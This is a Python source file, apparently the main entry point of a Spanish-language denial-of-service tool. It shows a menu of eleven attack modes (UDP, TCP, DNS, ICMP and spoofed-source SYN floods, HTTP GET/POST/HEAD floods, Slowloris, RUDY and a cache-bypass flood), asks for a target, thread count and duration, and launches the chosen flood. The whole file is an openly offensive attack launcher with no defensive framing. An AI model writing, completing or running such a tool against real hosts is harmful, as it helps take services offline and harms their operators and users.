# ══════════════════════════════════════════════════════════════

def main():
    print()
    print(Colorate.Diagonal(Col.DynamicMIX((Col.white, bpurple)), Center.XCenter(banner)))

    # ── Selección de modo ─────────────────────
    print(stage(f"{white}Selecciona el modo de ataque:", '+'))
    print()
    for layer_name, keys in LAYER_GROUPS:
        print(stage(f"{fluo2}{layer_name}", '─'))
        for k in keys:
            name, desc = MODES[k]
            root_note = f" {fluo}[root]{white}" if k in ("4", "5") else ""
            print(stage(f"  {fluo}{k:>2}{white} - {fluo2}{name:<22}{white}  —  {desc}{root_note}"))
        print()

    mode = ask(f"Modo [1-11]")
    if mode not in MODES:
        error("Opción inválida.")
    print()

    # ── Target ───────────────────────────────
    if mode in ('1', '2', '3', '4', '5'):
        raw = ask(f"IP o dominio objetivo")
    else:
        raw = ask(f"URL o dominio [{white}ej: https://tudominio.com{purple}]")
    print()

    ip, host, scheme, path, default_port = resolve_target(raw)
    print(stage(f"Resuelto: {fluo2}{host}{white} → {fluo}{ip}"))
    print()

    # ── Duración ─────────────────────────────
    duration = ask_duration()

    # ══ Modos ════════════════════════════════

    if mode == '1':  # UDP Flood
        port_in = ask(f"Puerto [{white}enter = todos aleatorios{purple}]")
        print()
        port = None
        if port_in:
            try:
                port = int(port_in)
                if port not in range(1, 65536):
                    raise ValueError
            except ValueError:
                error("Puerto inválido.")

        force_in = ask(f"Bytes por paquete [{white}enter = 1250{purple}]")
        print()
        force = 1250
        if force_in:
            try:
                force = int(force_in)
            except ValueError:
                error("Valor inválido.")

        threads = ask_threads(100)
        engine  = UDPFlood(ip, port, force, threads)

        print(stage(f"Iniciando {fluo2}UDP Flood{white} → {fluo}{ip}:{port or 'all'}{white}  |  {fluo}{threads}{white} hilos  |  {fluo}{force}B{white}/pkt"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. Total enviado: {fluo}{round(engine.total, 2)} {white}Gb.", '#'))

    elif mode == '6':  # HTTP GET Flood
        threads = ask_threads(100)
        url     = f"{scheme}://{host}{path}"
        engine  = HTTPGetFlood(url, threads)

        print(stage(f"Iniciando {fluo2}HTTP GET Flood{white} → {fluo2}{url}{white}  |  {fluo}{threads}{white} hilos"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.total}{white} peticiones ({fluo}{engine.ok}{white} ok / {fluo2}{engine.err}{white} err).", '#'))

    elif mode == '7':  # HTTP POST Flood
        body_in = ask(f"Tamaño del body en bytes [{white}enter = 4096{purple}]")
        print()
        body_size = 4096
        if body_in:
            try:
                body_size = int(body_in)
            except ValueError:
                error("Valor inválido.")

        threads = ask_threads(80)
        url     = f"{scheme}://{host}{path}"
        engine  = HTTPPostFlood(url, threads, body_size)

        print(stage(f"Iniciando {fluo2}HTTP POST Flood{white} → {fluo2}{url}{white}  |  {fluo}{threads}{white} hilos  |  {fluo}{body_size}B{white}/req"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.total}{white} peticiones ({fluo}{engine.ok}{white} ok / {fluo2}{engine.err}{white} err).", '#'))

    elif mode == '8':  # Slowloris
        conn_in = ask(f"Conexiones simultáneas [{white}enter = 200{purple}]")
        print()
        connections = 200
        if conn_in:
            try:
                connections = int(conn_in)
            except ValueError:
                error("Valor inválido.")

        interval_in = ask(f"Intervalo keepalive en segundos [{white}enter = 10{purple}]")
        print()
        interval = 10
        if interval_in:
            try:
                interval = int(interval_in)
            except ValueError:
                error("Valor inválido.")

        use_tls = scheme == 'https'
        engine  = Slowloris(host, default_port, connections, interval, use_tls)

        print(stage(f"Iniciando {fluo2}Slowloris{white} → {fluo2}{host}:{default_port}{white}  |  {fluo}{connections}{white} conexiones  |  keepalive {fluo}{interval}s"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.dead}{white} conexiones repuestas durante el ataque.", '#'))

    elif mode == '2':  # TCP Connect Flood
        port_in = ask(f"Puerto [{white}enter = {default_port}{purple}]")
        print()
        port = default_port
        if port_in:
            try:
                port = int(port_in)
                if port not in range(1, 65536):
                    raise ValueError
            except ValueError:
                error("Puerto inválido.")

        threads = ask_threads(150)
        engine  = TCPConnectFlood(ip, port, threads)

        print(stage(f"Iniciando {fluo2}TCP Connect Flood{white} → {fluo}{ip}:{port}{white}  |  {fluo}{threads}{white} hilos"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.total}{white} conexiones ({fluo}{engine.ok}{white} ok / {fluo2}{engine.err}{white} err).", '#'))

    elif mode == '3':  # DNS Flood
        dns_port_in = ask(f"Puerto DNS [{white}enter = 53{purple}]")
        print()
        dns_port = 53
        if dns_port_in:
            try:
                dns_port = int(dns_port_in)
                if dns_port not in range(1, 65536):
                    raise ValueError
            except ValueError:
                error("Puerto inválido.")

        threads = ask_threads(100)
        engine  = DNSFlood(ip, threads, dns_port)

        print(stage(f"Iniciando {fluo2}DNS Flood{white} → {fluo}{ip}:{dns_port}{white}  |  {fluo}{threads}{white} hilos"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.sent}{white} queries enviadas.", '#'))

    elif mode == '4':  # ICMP Flood
        payload_in = ask(f"Bytes por paquete ICMP [{white}enter = 1400{purple}]")
        print()
        payload_size = 1400
        if payload_in:
            try:
                payload_size = int(payload_in)
            except ValueError:
                error("Valor inválido.")

        threads = ask_threads(50)
        engine  = ICMPFlood(ip, threads, payload_size)

        print(stage(f"Iniciando {fluo2}ICMP Flood{white} → {fluo}{ip}{white}  |  {fluo}{threads}{white} hilos  |  {fluo}{payload_size}B{white}/pkt"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. Total enviado: {fluo}{round(engine.total, 2)} {white}Gb.", '#'))

    elif mode == '5':  # SYN Flood
        syn_port_in = ask(f"Puerto [{white}enter = {default_port}{purple}]")
        print()
        syn_port = default_port
        if syn_port_in:
            try:
                syn_port = int(syn_port_in)
                if syn_port not in range(1, 65536):
                    raise ValueError
            except ValueError:
                error("Puerto inválido.")

        threads = ask_threads(100)
        engine  = SYNFlood(ip, syn_port, threads)

        print(stage(f"Iniciando {fluo2}SYN Flood{white} → {fluo}{ip}:{syn_port}{white}  |  {fluo}{threads}{white} hilos  |  IP origen aleatoria"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.sent}{white} paquetes SYN enviados.", '#'))

    elif mode == '9':  # HTTP HEAD Flood
        threads = ask_threads(100)
        url     = f"{scheme}://{host}{path}"
        engine  = HTTPHeadFlood(url, threads)

        print(stage(f"Iniciando {fluo2}HTTP HEAD Flood{white} → {fluo2}{url}{white}  |  {fluo}{threads}{white} hilos"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.total}{white} peticiones ({fluo}{engine.ok}{white} ok / {fluo2}{engine.err}{white} err).", '#'))

    elif mode == '10':  # Rudy
        conn_in = ask(f"Conexiones simultáneas [{white}enter = 150{purple}]")
        print()
        connections = 150
        if conn_in:
            try:
                connections = int(conn_in)
            except ValueError:
                error("Valor inválido.")

        drip_in = ask(f"Intervalo drip en segundos [{white}enter = 10{purple}]")
        print()
        drip = 10
        if drip_in:
            try:
                drip = int(drip_in)
            except ValueError:
                error("Valor inválido.")

        use_tls = scheme == 'https'
        engine  = Rudy(host, default_port, path, connections, drip, use_tls)

        print(stage(f"Iniciando {fluo2}Rudy{white} → {fluo2}{host}:{default_port}{white}  |  {fluo}{connections}{white} conexiones  |  drip {fluo}{drip}s"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.dead}{white} conexiones repuestas durante el ataque.", '#'))

    elif mode == '11':  # Cache Bypass Flood
        threads = ask_threads(100)
        url     = f"{scheme}://{host}{path}"
        engine  = CacheBypassFlood(url, threads)

        print(stage(f"Iniciando {fluo2}Cache Bypass Flood{white} → {fluo2}{url}{white}  |  {fluo}{threads}{white} hilos"))
        print()
        engine.flood(duration)
        wait_and_stop(engine)

        print()
        print(stage(f"Parado. {fluo}{engine.total}{white} peticiones ({fluo}{engine.ok}{white} ok / {fluo2}{engine.err}{white} err).", '#'))

    print('\n')
    sleep(1)
    choice = ask(f"Volver al menú [1] o salir [2]", '-')
    if choice == '1':
        main()


if __name__ == '__main__':
    main()
